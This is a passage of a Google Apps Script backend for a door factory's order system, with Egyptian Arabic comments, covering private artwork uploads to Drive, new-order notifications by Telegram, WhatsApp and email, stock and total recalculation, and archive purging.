  if(PropertiesService.getScriptProperties().getProperty('ART_RETENTION_POLICY')!=='READY_72H_PERMANENT_V1')throw new Error('سياسة حفظ التصميمات غير مفعّلة؛ أعد المحاولة بعد تحديث المصنع');
  if(artExpired_(b.orderId))throw new Error('انتهت مدة حفظ تصميمات هذا الطلب؛ لا يمكن إعادة رفعها لنفس الطلب');
  if(!artOrderValid_(b.orderId)||!artRefValid_(b.ref)||!/^[a-f0-9]{64}$/.test(String(b.key||'')))throw new Error('بيانات إرفاق الطباعة غير صالحة');
  var original=artDecode_(b.data,5*1024*1024),preview=artDecode_(b.thumb,1024*1024);
  var hash=artHex_(Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256,original.bytes));
  var prior=artFind_(b.orderId,b.ref,true);
  if(prior){if(!artEqual_(prior[4],b.key)||!artEqual_(prior[5],hash))throw new Error('مرجع الطباعة مستخدم بتصميم مختلف');return {ok:true,ready:true};}
  assertLegacyCreate294_(b.orderId);
  var props=PropertiesService.getScriptProperties(),day=Utilities.formatDate(new Date(),'UTC','yyyy-MM-dd');
  var budgetKey='ART_BYTES_TODAY',countKey='ART_COUNT_TODAY';
  var sameDay=props.getProperty('ART_BUDGET_DAY')===day;
  var used=sameDay?Number(props.getProperty(budgetKey)||0):0,count=sameDay?Number(props.getProperty(countKey)||0):0,size=original.bytes.length+preview.bytes.length;
  if(used+size>200*1024*1024||count>=200)throw new Error('تم بلوغ حد رفع الصور اليومي؛ الملفات محفوظة على الجهاز');
  props.setProperty('ART_BUDGET_DAY',day);props.setProperty(budgetKey,String(used+size));props.setProperty(countKey,String(count+1));
  var folder=artPrivateFolder_(),f=null,t=null,registry=null;
  try{
    f=folder.createFile(Utilities.newBlob(original.bytes,original.mime,b.ref));
    f.setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|original');
    t=folder.createFile(Utilities.newBlob(preview.bytes,preview.mime,b.ref+'_preview'));
    t.setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|preview');
    if(f.getSharingAccess()!==DriveApp.Access.PRIVATE||t.getSharingAccess()!==DriveApp.Access.PRIVATE)throw new Error('تعذّر ضمان خصوصية ملف الطباعة');
    var record=[b.orderId,b.ref,f.getId(),t.getId(),b.key,hash,size,Date.now()];
    registry=folder.createFile(Utilities.newBlob(JSON.stringify(record),'application/json',artRegistryName_(b.orderId,b.ref)));
    registry.setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|registry');
    if(registry.getSharingAccess()!==DriveApp.Access.PRIVATE)throw new Error('تعذّر ضمان خصوصية سجل التصميم');
  }catch(e){
    var temporary=[[registry,artRegistryName_(b.orderId,b.ref),'registry'],[t,b.ref+'_preview','preview'],[f,b.ref,'original']];
    for(var rollback=0;rollback<temporary.length;rollback++){
      var part=temporary[rollback];if(!part[0])continue;
      try{part[0].setDescription('WPC_ART_V1|'+b.orderId+'|'+b.ref+'|'+part[2]);artPermanentlyRemove_(part[0].getId(),part[1],'WPC_ART_V1|'+b.orderId+'|'+b.ref+'|'+part[2],folder.getId());}
      catch(rollbackError){props.setProperty('ART_UPLOAD_ROLLBACK_FAILED','1');}
    }
    throw new Error('تعذّر حفظ صورة الطباعة بشكل خاص؛ أعد المحاولة');
  }
  return {ok:true,ready:true};
}
function artLinked__orig_(orderId,ref){
  var sh=sheet_(SHEET_ITEMS,HEAD_ITEMS),rows=itemRowsFor_(sh,orderId).rows;
  for(var i=0;i<rows.length;i++)if(String(rows[i][22]||'')===String(ref)||String(rows[i][23]||'')===String(ref))return true;
  return false;
}
function handlePrivateArt__orig_(action,p){
  var row=artFind_(String(p.orderId||''),String(p.ref||''));
  var apT0=Date.now(),factory=!!p.pw&&checkAdminPw_(p.pw,p.dev);perfAdd_('adminPw',Date.now()-apT0);
  var own=!factory&&row&&artSigned_(row,action,p);
  if(!row&&factory&&artExpired_(p.orderId))return {ok:false,expired:true,error:'انتهت مدة حفظ التصميم بعد ٣ أيام من جاهز للتحميل'};
  if(!row||(!factory&&!own))return {ok:false,error:'ملف الطباعة غير متاح بهذه الصلاحية'};
  if(artExpired_(row[0]))return {ok:false,expired:true,error:'انتهت مدة حفظ التصميم بعد ٣ أيام من جاهز للتحميل'};
  var privateFolder=artPrivateFolder_(),privateFolderId=privateFolder.getId(),fcT0=Date.now();
  for(var fileIndex=2;fileIndex<=3;fileIndex++){
    var checkFile=DriveApp.getFileById(String(row[fileIndex])),parentIt=checkFile.getParents(),inside=false;
    while(parentIt.hasNext())if(parentIt.next().getId()===privateFolderId)inside=true;
    if(!inside||checkFile.isTrashed()||checkFile.getSharingAccess()!==DriveApp.Access.PRIVATE||checkFile.getViewers().length||checkFile.getEditors().length)return {ok:false,error:'ملف التصميم غير متاح بشكل خاص'};
  }
  perfAdd_('fileChecks',Date.now()-fcT0);
  var linked=artLinked_(row[0],row[1]);
  if(action==='printStatus')return {ok:true,ready:true,linked:linked};
  if(!linked)return {ok:false,error:'ملف الطباعة لم يرتبط بطلب محفوظ بعد'};
  var folder=artPrivateFolder_(),file=DriveApp.getFileById(String(p.original)==='1'?row[2]:row[3]);
  var parents=file.getParents(),inFolder=false;while(parents.hasNext())if(parents.next().getId()===folder.getId())inFolder=true;
  if(!inFolder||file.isTrashed()||file.getSharingAccess()!==DriveApp.Access.PRIVATE)return {ok:false,error:'ملف الطباعة غير متاح بشكل خاص'};
  var rbT0=Date.now(),blob=file.getBlob(),bytes=blob.getBytes();if(bytes.length>5*1024*1024)return {ok:false,error:'ملف الطباعة أكبر من المسموح'};
  var dataUrl='data:'+blob.getContentType()+';base64,'+Utilities.base64Encode(bytes);perfAdd_('blobRead',Date.now()-rbT0);
  return {ok:true,dataUrl:dataUrl};
}
function validateOrderArtwork__orig_(o){
  var items=o.items||[],proofs=o.artProofs||{},known={},i; var regRows={};
  for(i=0;i<items.length;i++){
    var it=items[i];if(it.kind!=='door')continue;
    var title=String(it.title||'')+String(it.titleEn||'');
    var fields=[['printArt',!!it.print||/\(طباعة\)|\(Print\)/i.test(title),'الطباعة'],['engraveArt',!!it.hafr||/\(حفر\)|\(Carved\)/i.test(title),'الحفر']];
    for(var j=0;j<fields.length;j++){
      var field=fields[j][0],ref=String(it[field]||'');
      // رفع صورة الرسمة اختياري بطلب صريح من صاحب العمل: باب عليه طباعة/حفر بدون
      // مرفق يُقبل بالكود والوصف، والمصنع عنده كتالوج الرسومات المعتمدة. الرفض يفضل
      // ساريًا لمرفق غير صالح أو غير مثبت، ولمنع حذف مرفقات طلب محفوظ.
      if(!ref)continue;
      if(!artRefValid_(ref))throw new Error('مرجع صورة التصميم غير صالح');
      if(!regRows[ref])regRows[ref]=artFind_(o.id,ref);var row=regRows[ref];
      if(!row||!artEqual_(proofs[ref],artMac_(row[4],['attach',o.id,ref].join('|'))))throw new Error('التصميم غير مرفوع لهذا الطلب أو صلاحية إرفاقه غير صحيحة');
      known[ref]=true;
    }
  }
  var existing=itemRowsFor_(sheet_(SHEET_ITEMS,HEAD_ITEMS),o.id).rows;
  for(i=0;i<existing.length;i++)for(var c=22;c<=23;c++)if(existing[i][c]&&!known[String(existing[i][c])])throw new Error('لا يمكن حذف مرفق تصميم من طلب محفوظ عبر نسخة قديمة');
}

function notifyNewOrder_(o, displayNo, editCount, qty, rods, dueS) {
  var props = PropertiesService.getScriptProperties();
  var no = displayNo ? ('#' + displayNo + (editCount > 0 ? '/' + editCount : '')) : ('#' + o.id);
  var lines = [
    (o.replacesId ? '🔁 تعديل على طلب — ' : '📥 طلب جديد ') + no,
    'الموزّع: ' + (o.name || '—') + (o.phone ? ' (' + o.phone + ')' : ''),
  ];
  if (o.customer) lines.push('صاحب الأوردر: ' + o.customer);
  if (o.customerRegion) lines.push('عنوان العميل: ' + o.customerRegion);
  lines.push('القطع: ' + qty + (rods ? ' + ' + rods + ' عود' : '') + ' — الإجمالي: ' + (Number(o.total) || 0));
  lines.push('ميعاد التسليم: ' + dueS);
  var text = lines.join('\n');

  var tgT = props.getProperty('TELEGRAM_TOKEN'), tgC = props.getProperty('TELEGRAM_CHAT_ID');
  if (tgT && tgC) {
    try {
      UrlFetchApp.fetch('https://api.telegram.org/bot' + tgT + '/sendMessage', {
        method: 'post', muteHttpExceptions: true,
        payload: { chat_id: tgC, text: text }
      });
    } catch (e1) { logError_(e1); }
  }
  var cbP = props.getProperty('CALLMEBOT_PHONE'), cbK = props.getProperty('CALLMEBOT_KEY');
  if (cbP && cbK) {
    try {
      UrlFetchApp.fetch('https://api.callmebot.com/whatsapp.php?phone=' + encodeURIComponent(cbP)
        + '&text=' + encodeURIComponent(text) + '&apikey=' + encodeURIComponent(cbK), { muteHttpExceptions: true });
    } catch (e2) { logError_(e2); }
  }
  var mail = props.getProperty('NOTIFY_EMAIL');
  if (mail) {
    try { MailApp.sendEmail(mail, 'طلب جديد ' + no, text); } catch (e3) { logError_(e3); }
  }
}
// شغّلها من المحرر مرة واحدة: بتطلب الصلاحيات وبتبعت رسالة تجربة على القنوات المظبوطة
function testNotify() {
  notifyNewOrder_({ name: 'تجربة', phone: '0100000000', total: 0 }, 0, 0, 1, 0, addDaysIso_(Utilities.formatDate(new Date(), TZ, 'yyyy-MM-dd'), DUE_DEFAULT_DAYS_));
}

// بيرجّع رصيد أصناف طلب (قبل ما سطوره تتمسح) — بتتنادى من cancelOrder و deleteOrder
// بيعيد حساب إجماليات طلب (الكمية / عدد العيدان / المبلغ الكلي) من سطور Order_Items بتاعته
// ويحدّثهم في سطر الطلب بتبويب Orders — بتتنادى بعد أي تعديل يدوي على كمية/حذف صنف من شاشة المصنع
// ⚠️ بند «خدمة قص» كميته مربوطة بأبواب المقاس الخاص/الارتفاع غير الاستاندر.
// المصنع بيقدر يحذف باب أو ينقّص كميته من شاشته — والبند كان بيفضل بكميته
// القديمة، يعني العميل بيدفع قص لأبواب مش موجودة. الدالة دي بتعيد ضبط كمية
// بنود القص من الأبواب الموجودة فعليًا في الطلب، وبتمسح البند لو مبقاش ليه
// أبواب. بتتنادى بعد أي تعديل كمية أو حذف صنف.
function doorRowNeedsCut_(size, doorHeight) {
  if (/\(custom\)/i.test(String(size || ''))) return true;
  var h = Number(doorHeight) || 0;
  return !!h && h !== DOOR_STD_HEIGHT_;
}
function cutRowKey_(size, doorHeight) {
  return String(size || '') + '|' + (Number(doorHeight) || '');
}
// بترجّع عدد السطور اللي اتغيّرت — التطبيق محتاج يعرف عشان يرمي نسخته
// المحفوظة من أصناف الطلب. من غير كده أرقام الأصناف عنده بتبقى مزحلقة عن
// الشيت، وأول تعديل بعد كده بيوقع على الصنف الغلط (ITEM_MOVED_ERR_).
function syncCutRows_(shI, id) {
  var changed = 0;
  var got = itemRowsFor_(shI, id);
  var rows = got.rows, rowNums = got.rowNums;   // rowNums = رقم كل سطر في الشيت
  if (!rows.length) return 0;

  // need   = كمية الأبواب المحتاجة قص لكل مقاس (القص محسوب من المقاس نفسه)
  // group  = كمية كل أبواب المقاس مهما كانت — سقف بند التدعيم
  // ⚠️ التدعيم اختيار من الموزّع ومش متسجّل على سطر الباب، فالسيرفر مايعرفش
  // أنهي أبواب اتختارلها تدعيم. فبنقدر بس نتأكد إن البند مايزيدش عن أبواب
  // مقاسه الموجودة، ونمسحه لو المقاس ما بقاش فيه أبواب خالص. الاتجاه ده آمن:
  // مابيزوّدش على العميل أبدًا، وبيمنع إننا نحاسبه على باب اتشال.
  var need = {}, group = {}, total = 0, svcRows = [];
  for (var i = 0; i < rows.length; i++) {
    var r = rows[i];
    var type = String(r[3] || '');
    var qty = Number(r[10]) || 0;
    if (isServiceCode_(r[5])) { svcRows.push({ i: i, row: r }); continue; }
    if (type !== 'Door') continue;
    var k = cutRowKey_(r[6], r[19]);
    group[k] = (group[k] || 0) + qty;
    if (!doorRowNeedsCut_(r[6], r[19])) continue;
    need[k] = (need[k] || 0) + qty;
    total += qty;
  }
  if (!svcRows.length) return 0;

  // بنمسح من تحت لفوق عشان أرقام السطور ما تزحلقش
  for (var j = svcRows.length - 1; j >= 0; j--) {
    var c = svcRows[j];
    var key = cutRowKey_(c.row[6], c.row[19]);
    var cur = Number(c.row[10]) || 0;
    var want;
    // القص السيرفر بيستنتجه من المقاس نفسه. أي بند خدمة تاني (تدعيم/طباعة)
    // اختيار من الموزّع ومش متسجّل على سطر الباب — فبيتعامل بنفس الطريقة:
    // نقدر نقصّه لعدد أبواب مقاسه، مانقدرش نستنتجه.
    if (String(c.row[5]) !== CUT_SERVICE_CODE_) {
      // ⚠️ مافيش سطر للمقاس ده في group ممكن يكون معناه حاجتين: إما البند
      // قديم ومالوش مقاس مكتوب (مانخمّنش)، وإما المقاس اتشال بالكامل من
      // الطلب (لازم البند يتشال معاه). بنفرّق بينهم بوجود المقاس نفسه.
      if (!String(c.row[6] || '')) continue;
      want = Math.min(cur, group[key] || 0);
    } else {
      want = need.hasOwnProperty(key) ? need[key]
           : (svcRows.length === 1 ? total : null);   // بند قديم من غير مقاس
      if (want === null) continue;
    }
    if (want === cur) continue;
    var rowNo = rowNums[c.i];
    if (want <= 0) { shI.deleteRow(rowNo); changed++; continue; }
    var price = Number(c.row[11]) || 0;
    shI.getRange(rowNo, COL_ITEM_QTY, 1, 3).setValues([[want, price, price * want]]);   // Qty / Unit Price / Line Total
    changed++;
  }
  return changed;
}

function recomputeOrderTotals_(id) {
  var shI = sheet_(SHEET_ITEMS, HEAD_ITEMS);
  var qty = 0, rods = 0, total = 0;
  var valsI = itemRowsFor_(shI, id).rows;
  for (var i = 0; i < valsI.length; i++) {
    var type = String(valsI[i][3] || '');
    var unit = String(valsI[i][9] || '');
    var q = Number(valsI[i][10]) || 0;
    var code = String(valsI[i][5] || '');
    // بنود الخدمة بتتحسب في الفلوس بس — مش في عدد القطع ولا العيدان
    if (!isServiceCode_(code)) {
      if (type === 'Frame' || type === 'Bror') rods += (unit === 'set' ? q * 3 : q); else qty += q;
    }
    total += Number(valsI[i][12]) || 0;
  }
  total = Math.round(total * 100) / 100;
  var shO = sheet_(SHEET_ORDERS, HEAD_ORDERS);
  var r = findRow_(shO, id);
  if (r > 0) {
    shO.getRange(r, COL_TOTAL_QTY).setValue(qty);
    shO.getRange(r, COL_TOTAL_RODS).setValue(rods);
    shO.getRange(r, COL_TOTAL_AMT).setValue(total);
  }
  return { qty: qty, rods: rods, total: total };
}

// بيرجّع حالة الطلب من شيت Orders (نص فاضي لو مش موجود)
function orderStatus_(id){
  var sh = sheet_(SHEET_ORDERS, HEAD_ORDERS);
  var r = findRow_(sh, id);
  if (r < 0) return '';
  return String(sh.getRange(r, COL_STATUS).getValue() || '');
}

// بيقرا بيانات المخزون بتاعة صف صنف واحد (كود/عرض/كمية) — بيرجّع null لو مش باب
// أو مش متتبّع في المخزون (مقاس خاص/بدون كود).
// من صف مقروء خلاص — من غير أي نداء لـ Sheets
function stockItemFromValues_(vals){
  if (!vals || String(vals[3]) !== 'Door') return null;
  var code = String(vals[5] || '').trim();
  var w    = String(vals[COL_ITEM_WIDTH - 1] || '').trim();
  if (!code || !w) return null;
  return { kind: 'door', code: code, w: w, qty: Number(vals[10]) || 0 };
}

function stockItemFromRow_(sh, row){
  return stockItemFromValues_(sh.getRange(row, 1, 1, HEAD_ITEMS.length).getValues()[0]);
}

function restoreStockForOrderId_(id){ adjustStockForOrderId_(id, +1); }

// بيرجّع (+1) أو يخصم (-1) رصيد كل أبواب الطلب. الاتنين محتاجين نفس القراية،
// فالدالة واحدة — إلغاء الطلب بيرجّع، والرجوع من الإلغاء لحالة نشطة بيخصم تاني.
function adjustStockForOrderId_(id, dir){
  var shRS = sheet_(SHEET_ITEMS, HEAD_ITEMS);
  var valsRS = itemRowsFor_(shRS, id).rows;
  var itemsRS = [];
  for (var iRS = 0; iRS < valsRS.length; iRS++) {
    if (String(valsRS[iRS][0]) !== String(id)) continue;
    if (String(valsRS[iRS][3]) !== 'Door') continue;
    itemsRS.push({
      kind: 'door',
      code: valsRS[iRS][5] || '',
      w: valsRS[iRS][COL_ITEM_WIDTH - 1] || '',
      qty: valsRS[iRS][10] || 0
    });
  }
  adjustStockForItems_(itemsRS, dir);
}

// بيزوّد أو بيخصم من رصيد المخزون حسب أصناف الطلب (الأبواب اللي ليها مقاس قياسي بس — مقاس خاص مش متتبّع)
// dir: -1 للخصم (طلب جديد) أو +1 للرجوع (إلغاء/حذف طلب)
// ⚠️ كان فيه باجين هنا:
//
// ١) خصم ضايع لو الطلب فيه سطرين بنفس الكود والمقاس (وده بيحصل عادي — مثلاً باب
//    A01 مقاس 70 عادي + نفس الباب والمقاس نسخة حفر، أو الموزع ضاف نفس المقاس
//    مرتين). الكود كان بيقرا الأرصدة مرة واحدة في rowsAS قبل اللوب، وبعدين لكل
//    صنف يحسب "الرصيد القديم - الكمية" ويكتبه. فالسطر التاني كان بيقرا نفس الرصيد
//    القديم من الذاكرة (مش المحدَّث) ويكتب فوق خصم السطر الأول فيلغيه.
//    مثال حقيقي: رصيد 10، طلب فيه 3 + 2 → المفروض يبقى 5، وكان بيطلع 8.
//    الحل: نجمّع كل الكميات لكل (كود|مقاس) الأول، وبعدين نخصم مرة واحدة.
//
// ٢) بطء: كان بيعمل setValue مرتين لكل صنف جوه لوب — كل واحدة نداء منفصل لـ Sheets.
//    طلب فيه 10 أصناف = 20 نداء (ثواني بتتضاف على كل إرسال طلب). دلوقتي كتابة
//    واحدة مجمّعة على المدى كله.
function adjustStockForItems_(items, dir){
  if (STOCK_MANUAL_ONLY_294) return;   // v326: the user updates Stock by hand only; the app never moves it
  if (!items || !items.length) return;
  var shAS = sheet_(SHEET_STOCK, HEAD_STOCK);
  var lastAS = shAS.getLastRow();
  if (lastAS < 2) return;   // مفيش أرصدة متسجّلة أصلًا

  // ١) نجمّع المطلوب خصمه/رجوعه لكل (كود|مقاس)
  var deltas = {};
  for (var iAS = 0; iAS < items.length; iAS++) {
    var itAS = items[iAS];
    if (itAS.kind !== 'door') continue;
    var codeAS = doorCode_(itAS.code);
    var wAS    = String(itAS.w || '').trim();
    var qtyAS  = Number(itAS.qty) || 0;
    if (!codeAS || !wAS || !qtyAS) continue;   // مقاس خاص أو بدون كود = مش متتبّع في المخزون
    var keyAS = codeAS + '|' + wAS;
    deltas[keyAS] = (deltas[keyAS] || 0) + (dir * qtyAS);
  }
  var keys = Object.keys(deltas);
  if (!keys.length) return;

  // ٢) نطبّقهم على نسخة واحدة من الأرصدة
  var rng    = shAS.getRange(2, 1, lastAS - 1, 4);
  var rowsAS = rng.getValues();
  var now = new Date();
  var touched = false;
  // ⚠️ لو الشيت فيه صفين بنفس (الكود|المقاس) — وده بيحصل لو حد ضاف صف بالإيد —
  // الكود كان بيخصم الكمية من الصفين، يعني خصم مضاعف من رصيد حقيقي.
  // setStock بيحدّث أول صف مطابق بس، فبنمشي على نفس القاعدة: أول صف يفوز.
  var doneAS = {};
  for (var jAS = 0; jAS < rowsAS.length; jAS++) {
    var k = doorCode_(rowsAS[jAS][0]) + '|' + String(rowsAS[jAS][1]).trim();
    if (!(k in deltas) || doneAS[k]) continue;   // مش متتبّع في الطلب، أو اتعدّل خلاص
    doneAS[k] = true;
    rowsAS[jAS][2] = (Number(rowsAS[jAS][2]) || 0) + deltas[k];
    rowsAS[jAS][3] = now;
    touched = true;
  }

  // ٣) كتابة واحدة بدل نداءين لكل صنف
  if (touched) rng.setValues(rowsAS);
}

/* ------------------------------------------------------------
   تنضيف الأكواد القديمة في الشيت — تشغيل يدوي مرة واحدة (اختياري)
   ------------------------------------------------------------
   التطبيق والسيرفر بيتعاملوا مع A015 على إنه A013 في كل حتة، فالشغل ماشي
   صح من غير ما تعمل حاجة. الدالة دي بس لو حابب الشيت نفسه يتكتب بالكود
   الجديد (عشان اللي بيبص على الشيت مباشرة ما يلخبطش).

   طريقة التشغيل: من محرّر Apps Script اختار الدالة دي ودوس ▶ مرة واحدة.
   بتغيّر عمود الكود في تبويب الأصناف وتبويب المخزن بس — مفيش أي حاجة
   تانية بتتلمس، ومفيش كميات بتتغيّر. شغّلها وانت مطمّن إن عندك نسخة من
   الشيت (ملف ▸ عمل نسخة).
   ------------------------------------------------------------ */
function renameDoorCodesOnce(){
  var lock = LockService.getScriptLock();
  perfWait_(lock,30000);
  try{
    var n = 0;
    // أصناف الطلبات — عمود Colour Code (السادس في HEAD_ITEMS)
    var COL_CODE_ = HEAD_ITEMS.indexOf('Colour Code') + 1;
    var shI = sheet_(SHEET_ITEMS, HEAD_ITEMS), lastI = shI.getLastRow();
    if (lastI >= 2 && COL_CODE_ > 0) {
      var rng = shI.getRange(2, COL_CODE_, lastI - 1, 1), v = rng.getValues(), hit = false;
      for (var i = 0; i < v.length; i++) {
        var nw = doorCode_(v[i][0]);
        if (nw && nw !== String(v[i][0]).trim()) { v[i][0] = nw; hit = true; n++; }
      }
      if (hit) rng.setValues(v);
    }
    // المخزن — عمود الكود رقم ١
    var shS = sheet_(SHEET_STOCK, HEAD_STOCK), lastS = shS.getLastRow();
    if (lastS >= 2) {
      var rngS = shS.getRange(2, 1, lastS - 1, 1), vs = rngS.getValues(), hitS = false;
      for (var j = 0; j < vs.length; j++) {
        var nwS = doorCode_(vs[j][0]);
        if (nwS && nwS !== String(vs[j][0]).trim()) { vs[j][0] = nwS; hitS = true; n++; }
      }
      if (hitS) rngS.setValues(vs);
    }
    Logger.log('اتغيّر ' + n + ' صف');
    return n;
  } finally { try{ lock.releaseLock(); }catch(e){} }
}

/* ============================================================
   مساعدات
   ============================================================ */

// اسم المخزن بالإنجليزي عشان الشيت يفضل كله لغة واحدة
function warehouseEn_(w) {
  var map = { 'مصنع إنشاص': 'Enshas Factory', 'مصنع انشاص': 'Enshas Factory' };
  return map[w] || w || '';
}

// بيجيب التبويب، ولو مش موجود بيعمله بالعناوين ويظبّطه من الشمال لليمين
function sheet_(name, headers) {
  var ss = SpreadsheetApp.getActiveSpreadsheet();
  var sh = ss.getSheetByName(name);

  if (!sh) {
    sh = ss.insertSheet(name);
    sh.setRightToLeft(false);          // الشيت إنجليزي — الاتجاه من الشمال لليمين
    sh.appendRow(headers);
    sh.getRange(1, 1, 1, headers.length)
      .setFontWeight('bold')
      .setBackground('#2A1F18')
      .setFontColor('#F3EDE4');
    sh.setFrozenRows(1);
    sh.autoResizeColumns(1, headers.length);
  } else if (sh.getLastColumn() < headers.length) {
    // شيت موجود قبل إضافة عمود جديد (زي Available) — نكمّل العناوين الناقصة
    // في الآخر من غير ما نلمس البيانات القديمة
    var have = sh.getLastColumn();
    sh.getRange(1, have + 1, 1, headers.length - have)
      .setValues([headers.slice(have)])
      .setFontWeight('bold')
      .setBackground('#2A1F18')
      .setFontColor('#F3EDE4');
  }
  return sh;
}

// بيقرا صفوف شيت Orders من غير الأعمدة التقيلة اللي محدش بيستخدمها في القراءة:
//   عمود 13 (Pricing Terms) · عمود 14 (Message) · عمود 15 (Status Updated)
// عمود Message فيه نص رسالة الواتساب كاملة (~600 حرف للطلب الواحد)، وgetDataRange
// كان بيقراه لكل صف في كل نداء ويرميه. مع 500 طلب ده ~300 كيلوبايت بتتقري على
// الفاضي في كل فتحة لشاشة المصنع وكل فحص خلفي (كل 90 ثانية).
//
// بنرجّع الصفوف بنفس ترتيب الأعمدة الأصلي بالظبط، والتلاتة اللي مقريناهمش بيبقوا
// نص فاضي في مكانهم — كده كل الكود اللي بيقرا rows[i][N] يفضل شغّال زي ما هو
// من غير أي تغيير في الأرقام.
function readOrderRows_(sh) {
  var last = sh.getLastRow();
  if (last < 2) return [];
  var n = last - 1;
  // ⚠️ الفجوة (الأعمدة اللي بنعدّيها) كانت أرقام مكتوبة: 12 / 16 / تلات خانات
  // فاضية. لو حد زوّد عمود قبلها، القراءة كانت بتترزّع كلها — الحالة تتقري
  // من خانة الرسالة، والعميل من خانة الأرشيف، في كل طلب وفي صمت.
  // بقت مشتقّة من GAP_COLS_ نفسها، والاختبار بيتأكد إن الأسامي هي هي.
  // الفجوة مش متعرّفة (الأسامي اتغيّرت)؟ اقرا الجدول كله — الصح أهم من السرعة.
  if (!GAP_FIRST_COL_) return sh.getRange(2, 1, n, HEAD_ORDERS.length).getValues();
  var gapFrom = GAP_FIRST_COL_;                    // أول عمود في الفجوة (1-based)
  var gapLen  = GAP_COLS_.length;
  var head = sh.getRange(2, 1, n, gapFrom - 1).getValues();
  var afterFrom = gapFrom + gapLen;
  var afterLen  = HEAD_ORDERS.length - (afterFrom - 1);
  var tail = afterLen > 0 ? sh.getRange(2, afterFrom, n, afterLen).getValues() : null;
  var blanks = [];
  for (var g = 0; g < gapLen; g++) blanks.push('');
  var out = [];
  for (var i = 0; i < n; i++) {
    out.push(tail ? head[i].concat(blanks, tail[i]) : head[i].concat(blanks));
  }
  return out;
}

// تعديل مباشر من شاشة المصنع (كمية / حذف صنف) = تعديل فعلي: عدّاد التعديل في الطلب بيزيد ١
// (٣٦٤ ← ٣٦٤/١ ← ٣٦٤/٢). بيتنادى جوه القفل بعد نجاح الكتابة.
function bumpEditCount_(id) {
  var shB = sheet_(SHEET_ORDERS, HEAD_ORDERS);
  var rB = findRow_(shB, id);
  if (rB < 0) return null;
  var cellB = shB.getRange(rB, COL_EDIT_COUNT);
  var nB = (Number(cellB.getValue()) || 0) + 1;
  cellB.setValue(nB);
  return { editCount: nB, displayNo: shB.getRange(rB, COL_DISPLAY_NO).getValue() };
}

// ===== أرشيف المحذوف + المسح التلقائي بعد ٣٠ يوم (v377) =====
// «حذف» من شاشة المصنع بينقل الطلب لأرشيف المحذوف (deletedArchiveV1)، وأي طلب
// مؤرشف (مسلَّم أو محذوف) عدّى على أرشفته ٣٠ يوم بيتمسح نهائي من الشيت وأصنافه.
// ⚠️ حدود الأمان:
//  - المسح بيعتمد على عمود «Archived At» بس. الطلبات اللي اتأرشفت قبل الميزة
//    (العمود فاضي) ما بتتمسحش أوتوماتيك أبدًا — تتعدّ في skippedNoDate وتتمسح
//    يدوي بزرار «حذف المؤرشف». مفيش تخمين تاريخ من أعمدة تانية.
//  - الطلبات النشطة (Archived != Y) مش بيتقرب لها.
//  - بيانات الأجهزة (التطبيق) مالهاش علاقة بالمسح ده — ده شيت المصنع بس.
var ARCHIVE_PURGE_DAYS_ = 30;
// قرار المستخدم (٢٠٢٦-١١-٢٨): المسح التلقائي بعد ٣٠ يوم يشمل بس اللي اتأرشف بعد
// التحديث ده. لحظة تفعيل المسح بتتسجّل في ARCHIVE_PURGE_START أول مرة الصيانة
// تشتغل — أي أرشفة أقدم منها (بما فيها المسلَّم القديم اللي التصفية بترجّعه
// بتاريخ تسليمه) بتفضل للمسح اليدوي بس.
function purgeStartMs_() {
  return Number(PropertiesService.getScriptProperties().getProperty('ARCHIVE_PURGE_START') || 0);
}
function purgeOldArchived_() {
  var sh = sheet_(SHEET_ORDERS, HEAD_ORDERS);
  var last = sh.getLastRow();
  var out = { purged: 0, skippedNoDate: 0, skippedOld: 0, skippedDeleted: 0, ids: [] };
  if (last < 2) return out;
  var cutoff = Date.now() - ARCHIVE_PURGE_DAYS_ * 24 * 60 * 60 * 1000;
  var pStart = purgeStartMs_();
  var vals = sh.getRange(2, 1, last - 1, HEAD_ORDERS.length).getValues();
  var archAt_ = function (i) { var v = vals[i][COL_ARCHIVED_AT - 1]; return v ? new Date(v).getTime() : 0; };
  var isOld_ = function (i) {
    if (String(vals[i][COL_ARCHIVED - 1] || '') !== 'Y') return false;
    // v409: المحذوف (عمود Deleted At فيه تاريخ) مش داخل المسح التلقائي خالص —
    // بيتشال بس بإيد المصنع من شاشة الأرشيف. قرار صاحب التطبيق 2026-12-14.
    if (vals[i][COL_DELETED_AT - 1]) return false;
    var t = archAt_(i);
    return t && t >= pStart && t <= cutoff;   // بعد التفعيل + عدّى ٣٠ يوم
  };
  var delIds = [], pairs = [];
  var i = vals.length - 1;
  while (i >= 0) {
    if (String(vals[i][COL_ARCHIVED - 1] || '') === 'Y') {
      var tt = archAt_(i);
      if (vals[i][COL_DELETED_AT - 1]) out.skippedDeleted++;   // v409: المحذوف ما بيتمسحش أوتوماتيك
      else if (!tt) out.skippedNoDate++;
      else if (tt < pStart) out.skippedOld++;   // اتأرشف قبل تفعيل المسح — يدوي بس
    }
    if (!isOld_(i)) { i--; continue; }
    // كتلة متجاورة من اللي عدّى ٣٠ يوم — من الآخر للأول عشان أرقام الصفوف ما تتغيّرش
    var end = i;
    while (i >= 0 && isOld_(i)) {
      delIds.push(String(vals[i][0]));
      pairs.push([String(vals[i][0]), String(vals[i][COL_PHONE - 1] || '')]);
      i--;
    }
    var start = i + 1;
    sh.deleteRows(start + 2, end - start + 1);
  }
  if (delIds.length) {
    var shI = sheet_(SHEET_ITEMS, HEAD_ITEMS);
    clearItemRowsMany_(shI, delIds);
    recordDeleted327_(pairs);
  }
  out.purged = delIds.length; out.ids = delIds;
  return out;
}
// تصفية مرة واحدة: أي طلب حالته «تم التسليم» ومش متعلّم مؤرشف (اتسلّم قبل
// الأرشفة التلقائية) يتعلّم — وتاريخ أرشفته = تاريخ التسليم/التحديث المسجّل،
// عشان يظهر في الأرشيف بتاريخه الصح. تاريخه أقدم من ARCHIVE_PURGE_START
// بطبيعته، فالمسح التلقائي مش هيقربه (قرار المستخدم: الأوتوماتيك للي اتأرشف
// بعد التحديث بس). بينفّذ مرة واحدة بس مع أول تشغيل يومي.
function backfillDeliveredArchive_() {
  var sh = sheet_(SHEET_ORDERS, HEAD_ORDERS);
  var last = sh.getLastRow();
  if (last < 2) return 0;
  var vals = sh.getRange(2, 1, last - 1, HEAD_ORDERS.length).getValues();
  var n = 0;
  for (var i = 0; i < vals.length; i++) {
    if (String(vals[i][COL_STATUS - 1] || '') === 'Delivered' && String(vals[i][COL_ARCHIVED - 1] || '') !== 'Y') {
